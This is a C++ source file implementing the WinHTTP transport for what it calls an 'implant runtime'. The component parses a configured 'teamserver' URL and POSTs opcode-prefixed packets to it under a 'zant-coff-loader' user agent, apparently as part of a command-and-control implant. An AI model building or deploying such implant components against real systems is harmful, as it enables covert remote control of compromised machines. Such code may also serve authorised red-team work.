// Implements the WinHTTP transport used by the implant runtime.

#include "transport.h"

#include <stdexcept>
#include <string>

#include <windows.h>
#include <winhttp.h>

#pragma comment(lib, "winhttp.lib")

namespace zant::runtime {

namespace {

// Converts UTF-8 configuration strings into the UTF-16 form expected by WinHTTP.
std::wstring utf8_to_wide(const std::string& value) {
    if (value.empty()) {
        return {};
    }

    const int needed = MultiByteToWideChar(CP_UTF8, 0, value.c_str(), -1, nullptr, 0);
    if (needed <= 0) {
        throw std::runtime_error("failed to convert UTF-8 string to UTF-16");
    }

    std::wstring wide(static_cast<std::size_t>(needed - 1), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, value.c_str(), -1, wide.data(), needed);
    return wide;
}

// RAII wrapper so early returns and exceptions still close WinHTTP handles.
class WinHttpHandle {
public:
    WinHttpHandle() = default;
    explicit WinHttpHandle(HINTERNET handle) : handle_(handle) {}
    ~WinHttpHandle() {
        if (handle_ != nullptr) {
            WinHttpCloseHandle(handle_);
        }
    }

    WinHttpHandle(const WinHttpHandle&) = delete;
    WinHttpHandle& operator=(const WinHttpHandle&) = delete;

    WinHttpHandle(WinHttpHandle&& other) noexcept : handle_(other.handle_) {
        other.handle_ = nullptr;
    }

    HINTERNET get() const {
        return handle_;
    }

private:
    HINTERNET handle_ = nullptr;
};

}  // namespace

/**
 * Parses the configured teamserver URL into WinHTTP connection parts.
 *
 * @param config Runtime configuration containing the teamserver URL.
 * @return None.
 */
TransportClient::TransportClient(const Config& config) : timeout_ms_(config.request_timeout_seconds * 1000) {
    URL_COMPONENTS components{};
    components.dwStructSize = sizeof(components);
    components.dwSchemeLength = static_cast<DWORD>(-1);
    components.dwHostNameLength = static_cast<DWORD>(-1);
    components.dwUrlPathLength = static_cast<DWORD>(-1);
    components.dwExtraInfoLength = static_cast<DWORD>(-1);

    auto url = utf8_to_wide(config.teamserver_url);
    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &components)) {
        throw std::runtime_error("failed to parse teamserver URL");
    }

    host_ = std::wstring(components.lpszHostName, components.dwHostNameLength);
    path_ = std::wstring(components.lpszUrlPath, components.dwUrlPathLength);
    if (components.dwExtraInfoLength > 0) {
        path_.append(components.lpszExtraInfo, components.dwExtraInfoLength);
    }
    if (path_.empty()) {
        path_ = L"/";
    }

    port_ = components.nPort;
    secure_ = components.nScheme == INTERNET_SCHEME_HTTPS;
}

/**
 * Sends a packet over HTTP POST and returns the raw response bytes.
 *
 * @param request_body Opcode-prefixed packet bytes.
 * @return Raw response payload from the teamserver.
 */
std::vector<std::uint8_t> TransportClient::post_packet(
    const std::vector<std::uint8_t>& request_body,
    const std::wstring& extra_headers) const {
    WinHttpHandle session(WinHttpOpen(L"zant-coff-loader/1.0",
                                      WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                      WINHTTP_NO_PROXY_NAME,
                                      WINHTTP_NO_PROXY_BYPASS,
                                      0));
    if (session.get() == nullptr) {
        throw std::runtime_error("WinHttpOpen failed");
    }

    WinHttpSetTimeouts(session.get(), timeout_ms_, timeout_ms_, timeout_ms_, timeout_ms_);

    WinHttpHandle connection(WinHttpConnect(session.get(), host_.c_str(), port_, 0));
    if (connection.get() == nullptr) {
        throw std::runtime_error("WinHttpConnect failed");
    }

    const DWORD flags = secure_ ? WINHTTP_FLAG_SECURE : 0;
    WinHttpHandle request(WinHttpOpenRequest(connection.get(),
                                             L"POST",
                                             path_.c_str(),
                                             nullptr,
                                             WINHTTP_NO_REFERER,
                                             WINHTTP_DEFAULT_ACCEPT_TYPES,
                                             flags));
    if (request.get() == nullptr) {
        throw std::runtime_error("WinHttpOpenRequest failed");
    }

    std::wstring headers = L"Content-Type: application/octet-stream\r\n";
    headers += extra_headers;
    if (!WinHttpSendRequest(request.get(),
                            headers.c_str(),
                            static_cast<DWORD>(-1),
                            request_body.empty() ? WINHTTP_NO_REQUEST_DATA : const_cast<std::uint8_t*>(request_body.data()),
                            static_cast<DWORD>(request_body.size()),
                            static_cast<DWORD>(request_body.size()),
                            0)) {
        throw std::runtime_error("WinHttpSendRequest failed");
    }

    if (!WinHttpReceiveResponse(request.get(), nullptr)) {
        throw std::runtime_error("WinHttpReceiveResponse failed");
    }

    DWORD status_code = 0;
    DWORD status_size = sizeof(status_code);
    if (!WinHttpQueryHeaders(request.get(),
                             WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                             WINHTTP_HEADER_NAME_BY_INDEX,
                             &status_code,
                             &status_size,
                             WINHTTP_NO_HEADER_INDEX)) {
        throw std::runtime_error("WinHttpQueryHeaders failed");
    }

    if (status_code != 200) {
        throw std::runtime_error("teamserver returned HTTP status " + std::to_string(status_code));
    }

    std::vector<std::uint8_t> response;
    DWORD available = 0;
    do {
        available = 0;
        if (!WinHttpQueryDataAvailable(request.get(), &available)) {
            throw std::runtime_error("WinHttpQueryDataAvailable failed");
        }

        if (available == 0) {
            break;
        }

        const auto offset = response.size();
        response.resize(offset + available);
        DWORD read = 0;
        if (!WinHttpReadData(request.get(), response.data() + offset, available, &read)) {
            throw std::runtime_error("WinHttpReadData failed");
        }
        response.resize(offset + read);
    } while (available > 0);

    return response;
}

}  // namespace zant::runtime
